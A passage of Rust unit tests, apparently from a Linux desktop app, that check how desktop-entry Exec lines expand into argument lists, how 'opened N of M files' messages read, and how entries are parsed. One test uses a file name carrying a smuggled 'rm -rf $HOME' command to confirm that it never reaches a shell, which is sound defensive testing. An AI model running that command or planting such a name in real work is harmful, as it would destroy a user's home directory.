        assert_eq!(seen.len(), 3, "one at a time");
        assert_eq!(each_or_all(&files, true, |_| Ok(())), (3, None));
        // (all at once: all or none)
        assert_eq!(each_or_all(&files, false, |some| if some.len() == 3 { Ok(()) } else { Err("split".into()) }), (3, None));
        assert_eq!(each_or_all(&files, false, |_| Err("no".into())), (0, Some("no".to_string())));
    }

    /// only files that were started are counted as opened (#988)
    #[test]
    fn what_is_said_counts_only_files_that_opened() {
        assert_eq!(opened_text(3, 0, 0, None), None);
        assert_eq!(opened_text(0, 1, 0, Some("Opening files needs xdg-open")), Some(("Opening files needs xdg-open".to_string(), true)));
        assert_eq!(opened_text(0, 20, 5, Some("why")).unwrap().0, "Opened 0 of the 25 files: 20 couldn't be opened (why), and the other 5 weren't tried, so as not to open too many at once. Select them and open them next");
        assert_eq!(opened_text(18, 2, 0, Some("why")), Some(("Opened 18 of the 20 files: the other 2 couldn't be opened (why)".to_string(), true)));
        let (said, error) = opened_text(20, 0, 5, None).unwrap();
        assert!(said.starts_with("Opened 20 of the 25 files: the other 5 weren't") && !error, "{said}");
    }

    #[test]
    fn command_lines_become_words_never_a_shell() {
        let f = [PathBuf::from("/tmp/My File; rm -rf $HOME.txt"), PathBuf::from("/tmp/b")];
        assert_eq!(exec_argv("gimp %F", &f), ["gimp", "/tmp/My File; rm -rf $HOME.txt", "/tmp/b"]);
        // (%U: addresses (#615))
        assert_eq!(exec_argv("gimp %U", &f), ["gimp", "file:///tmp/My%20File%3B%20rm%20-rf%20%24HOME.txt", "file:///tmp/b"]);
        // (the app's name, icon and entry put in where it asks (#616))
        let app = App { id: "x.desktop".into(), name: "My App".into(), exec: String::new(), icon: "my-icon".into(), terminal: false, mimes: Vec::new(), shown: true, location: PathBuf::from("/usr/share/applications/x.desktop"), dir: None };
        assert_eq!(exec_argv_of("run --name %c %i -k %k %F", &f[1..], Some(&app)), ["run", "--name", "My App", "--icon", "my-icon", "-k", "/usr/share/applications/x.desktop", "/tmp/b"]);
        assert_eq!(exec_argv("mpv --player-operation-mode=pseudo-gui -- %f", &f), ["mpv", "--player-operation-mode=pseudo-gui", "--", "/tmp/My File; rm -rf $HOME.txt"]);
        assert_eq!(exec_argv("\"/opt/My App/run\" --name \"a b\" %i %c", &f[..1]), ["/opt/My App/run", "--name", "a b", "/tmp/My File; rm -rf $HOME.txt"]);
        assert_eq!(exec_argv("app --pct=100%% %F", &f[1..]), ["app", "--pct=100%", "/tmp/b"]);
        assert_eq!(exec_argv("plain", &[]), ["plain"]);
        // (an empty word you wrote stays one; a field with nothing to give doesn't make one (#1276))
        assert_eq!(exec_argv("viewer --title \"\" %F", &f[1..]), ["viewer", "--title", "", "/tmp/b"]);
        assert_eq!(exec_argv("viewer \"%f\" %u %F %i", &[]), ["viewer"]);
        // (%%F is a percent sign and an F (#1275))
        assert!(one_at_a_time("viewer --format %%F %f") && !one_at_a_time("viewer %f %F") && !one_at_a_time("viewer %%f") && one_at_a_time("sh -c \"x %u\""));
        assert_eq!(exec_argv("viewer --format %%F %f", &f[1..]), ["viewer", "--format", "%F", "/tmp/b"]);
        // (names that aren't text stay the two they are (#1274))
        use std::os::unix::ffi::OsStringExt;
        let odd: Vec<PathBuf> = [0xfe, 0xff].iter().map(|b| OsString::from_vec(vec![b'/', b'a', *b]).into()).collect();
        for exec in ["v %F", "v"] {
            assert_eq!(exec_argv(exec, &odd)[1..], [odd[0].as_os_str(), odd[1].as_os_str()]);
        }
        assert_eq!(exec_argv("v %U", &odd), ["v", "file:///a%FE", "file:///a%FF"]);
        assert_eq!(exec_argv("sh -c \"v %f\"", &odd)[2].clone().into_vec(), b"v '/a\xfe'");
        // (a shell command in one quoted word: the name in it quoted for that shell)
        assert_eq!(exec_argv("sh -c \"tool %f\"", &f[..1]), ["sh", "-c", "tool '/tmp/My File; rm -rf $HOME.txt'"]);
        assert_eq!(exec_argv("sh -c \"tool %F\"", &f), ["sh", "-c", "tool '/tmp/My File; rm -rf $HOME.txt' '/tmp/b'"]);
    }

    /// yours with Hidden=true hides the system's of that id (#612)
    /// an app is told of your click (the token), and only the one it was asked for
    #[test]
    fn started_apps_get_the_token() {
        let d = std::env::temp_dir().join(format!("strata-token-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&d);
        let said = |name: &str, token: Option<&str>| {
            let f = d.join(name);
            let mut c = Command::new("sh");
            // (Strata's own, from when it was started, isn't handed on)
            c.env("XDG_ACTIVATION_TOKEN", "old").arg("-c").arg("echo \"[$XDG_ACTIVATION_TOKEN$DESKTOP_STARTUP_ID]\" > \"$0.part\"; mv \"$0.part\" \"$0\"").arg(&f);
            with_token(token.map(String::from), || start(&mut c)).unwrap();
            for _ in 0..200 {
                if let Ok(t) = std::fs::read_to_string(&f) {
                    return t.trim().to_string();
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
            String::new()
        };
        assert_eq!(said("a", Some("t1")), "[t1t1]");
        assert_eq!(said("b", None), "[]");
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn a_hidden_entry_of_yours_hides_the_systems() {
        let d = std::env::temp_dir().join(format!("strata-apps-{}", std::process::id()));
        let (mine, sys) = (d.join("mine"), d.join("sys"));
        std::fs::create_dir_all(&mine).unwrap();
        std::fs::create_dir_all(&sys).unwrap();
        std::fs::write(mine.join("ed.desktop"), "[Desktop Entry]\nType=Application\nName=Ed\nExec=ed\nHidden=true\n").unwrap();
        std::fs::write(sys.join("ed.desktop"), "[Desktop Entry]\nType=Application\nName=Ed\nExec=ed\n").unwrap();
        std::fs::write(sys.join("vi.desktop"), "[Desktop Entry]\nType=Application\nName=Vi\nExec=vi %F\n").unwrap();
        let apps = read_apps(&[mine, sys.clone()]);
        assert_eq!(apps.iter().map(|a| a.id.as_str()).collect::<Vec<_>>(), ["vi.desktop"]);
        assert_eq!(apps[0].location, sys.join("vi.desktop"));
        let _ = std::fs::remove_dir_all(&d);
    }

    #[test]
    fn entries_are_read() {
        let a = parse("x.desktop", "[Desktop Entry]\nType=Application\nName=Viewer\nExec=viewer %f\nIcon=viewer\nMimeType=image/png;image/jpeg;\n[Desktop Action New]\nName=Other\nExec=other\n").unwrap();
        assert_eq!((a.name.as_str(), a.exec.as_str()), ("Viewer", "viewer %f"));
        assert_eq!(a.mimes, ["image/png", "image/jpeg"]);
        // (its names in other languages aren't used when English is spoken, as in the tests)
        assert_eq!(parse("x.desktop", "[Desktop Entry]\nType=Application\nName[es]=Visor\nName=Viewer\nExec=x\n").unwrap().name, "Viewer");
        assert!(parse("x.desktop", "[Desktop Entry]\nType=Application\nName=Gone\nExec=x\nHidden=true\n").is_none());
        assert!(parse("x.desktop", "[Desktop Entry]\nType=Link\nName=L\nURL=x\n").is_none());
    }
}
